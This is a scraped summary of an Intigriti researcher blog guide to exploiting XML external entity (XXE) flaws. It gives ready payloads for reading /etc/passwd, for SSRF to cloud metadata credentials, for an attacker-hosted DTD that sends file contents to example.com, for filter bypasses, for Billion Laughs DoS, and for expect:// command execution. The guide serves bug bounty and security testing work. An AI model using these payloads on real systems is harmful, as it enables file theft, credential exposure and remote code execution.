# Intigriti - XXE: A complete guide to exploiting advanced XXE (blackbird-eu, 2025-03-11, upd 2026-10-15)
Source: https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-advanced-xxe-vulnerabilities
Scraped: 2026-11-29

## Where to look
XML-based web services (SOAP/REST/RPC accepting XML), import/export features, RSS/Atom feed processors, document viewers/converters (DOCX/XLSX), file uploads processing XML (SVG). Rule of thumb: any component accepting arbitrary XML. Quick tip (Intigriti): add a Burp match&replace Content-Type application/json -> text/xml, then look for XML parsing errors.

## Vulnerable code conditions (PHP libxml)
3 conditions facilitate XXE: no input validation; parser supports entities (LIBXML_NOENT flag); parser auto-loads external DTDs (LIBXML_DTDLOAD flag).

## Simple XXE + SSRF
```
<!DOCTYPE data [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data><post><post_title>&xxe;</post_title>...</post></data>
```
SSRF: `<!ENTITY ssrf SYSTEM "https://169.254.169.254/latest/meta-data/iam/security-credentials/admin">`.
Realistic: inject different parameters, observe response changes (not always whole-object reflection).

## Advanced

### External DTD to bypass file:// filtering
When file:// is stripped/blocked locally, host the DTD externally so file:// never appears in the request to the target.
xxe.dtd on attacker server:
```
<!ENTITY % hostname SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; xxe SYSTEM 'http://example.com/?c=%hostname;'>">
%e;
%xxe;
```
In-band: `<!DOCTYPE data [ <!ENTITY % xxe SYSTEM "https://example.com/xxe.dtd"> %xxe; ]>...`

### Parameter entity to bypass `&` stripping
If the app strips `&` (general entity refs), use parameter entities (declared `<!ENTITY % name "value">`, referenced `%name;`, only in the DTD):
```
<!DOCTYPE root [ <!ENTITY % xxe SYSTEM "http://example.com/"> %xxe; ]>
<root></root>
```

### Billion Laughs (resource exhaustion DoS)
When entity expansion limits are unset: recursive entity declarations e/e1/e2/e3 each 10x prior -> exponential expansion, memory exhaustion, crash. Small payload, huge expansion. Only test DoS when program permits.

### UTF-7 encoding bypass
If parser accepts multiple encodings, send payload as UTF-7 to bypass keyword/symbol blacklists. Set the XML prolog `<?xml version="1.0" encoding="UTF-7"?>` and encode (e.g. `+ADw-+ACE-DOCTYPE...` = `<!DOCTYPE...`).

### XXE -> RCE (PHP wrappers)
- expect:// (if Expect PHP module enabled): `<!ENTITY exec SYSTEM "expect://whoami">` runs system commands via PTY.
- Other usable wrappers: PHP filter, PHAR, ZIP/JAR (read files inside archives), data, gopher, ftp, dict.
- PHP filter: `php://filter/convert.base64-encode/resource=/path/to/file.php` - base64 the PHP source (avoids breaking the parser on `<?php`).
- PHAR: `phar:///path/to/file.phar/internal/file.php` - read files inside a PHAR; can also trigger insecure deserialization (phar metadata unserialize).
Note: non-native wrappers need their extension/module enabled.

### Second-order XXE
Payload stored first, retrieved and parsed later (async import features: upload queued -> background worker parses). Harder to spot (delayed/unpredictable). Track ALL XML data flows through the app/API, not just entry points.

## Takeaway
XXE harder to spot now (hardened parsers, awareness) but impact stays severe: internal file read, internal network reach, sometimes RCE. Test against all these methods.
